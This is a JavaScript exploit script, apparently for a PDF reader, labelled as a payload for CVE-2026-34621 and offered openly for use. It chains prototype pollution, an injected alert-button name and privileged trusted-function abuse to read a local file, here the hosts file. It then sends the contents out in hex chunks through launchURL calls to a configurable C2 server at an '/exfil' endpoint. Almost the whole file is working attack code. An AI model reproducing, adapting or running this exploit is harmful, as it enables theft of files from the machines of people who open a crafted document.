// ============================================================
// Cross‑Platform Payload for CVE‑2026‑34621
// Works on Windows and macOS
// ============================================================

// --- OS Detection ---
var isWindows = app.platform.toLowerCase().indexOf("win") !== -1;
var isMac = app.platform.toLowerCase().indexOf("mac") !== -1;
var targetFile = "";

if (isWindows) {
    targetFile = "/C/Windows/System32/drivers/etc/hosts";   // Windows
} else if (isMac) {
    targetFile = "/etc/hosts";                              // macOS (also works on Linux)
} else {
    // Fallback: try a common file
    targetFile = "/etc/hosts";
}

// --- Original exploitaton chain (unchanged) ---
global.stealfile = function readFileAndExfiltrate() {
    try {
        app.beginPriv();
        var stream = util.readFileIntoStream(targetFile, false);
        app.endPriv();

        if (!stream) {
            // app.alert("Stream is null");
            return false;
        }

        var hexData = stream.read(5242880); // Already hex data
        if (!hexData || hexData.length === 0) {
            // app.alert("No data read");
            return false;
        }

        // C2 configuration (update with your server)
        var C2_HOST = "192.168.56.1";   // change to your IP
        var C2_PORT = "45191";
        var chunkSize = 1000;
        var totalChunks = Math.ceil(hexData.length / chunkSize);
        
        for (var i = 0; i < hexData.length; i += chunkSize) {
            var chunk = hexData.substring(i, i + chunkSize);
            var chunkNum = (i / chunkSize) + 1;
            
            var url = "http://" + C2_HOST + ":" + C2_PORT + "/exfil?file=hosts&size=" +
                      hexData.length + "&chunk=" + chunkNum + "&total=" + totalChunks +
                      "&data=" + encodeURIComponent(chunk);
            
            app.launchURL(url, false);
        }
        
        return true;

    } catch(e) {
        // app.alert("Error: " + e);
        return false;
    }
};

// --- Prototype pollution + trusted function abuse (unchanged) ---
global.A = () => {
    global.B = function(functionRef) {
        try {
            stream = {
                'read': app.trustedFunction.bind(app, functionRef)
            };
            ob = {
                'getFullName': SOAP.stringFromStream.bind(SOAP, stream)
            };
            Object.prototype.__defineGetter__('swConn', () => { return ob; });
            data = { 'WT': '' };
            this.dirty = false;
            fakeobj = {
                'lastIndexOf': SilentDocCenterLogin.bind(app, data, {}),
                'substring': () => { throw Error(''); }
            };
            this.__defineGetter__('path', () => { return fakeobj; });
            ANShareFile({ 'doc': eval('this') });
        } catch (e) {}
    };
};

buttons = {
    "a(a(a'); }); global.A(); throw Error('oops'); //": 0
};

try {
    ANFancyAlertImpl('', [], 0, buttons, 0, 0, 0, 0, 0);
} catch (e) {}

delete Object.prototype.swConn;

// --- Trigger the exploit ---
global.B(global.stealfile);                   
global.stealfile();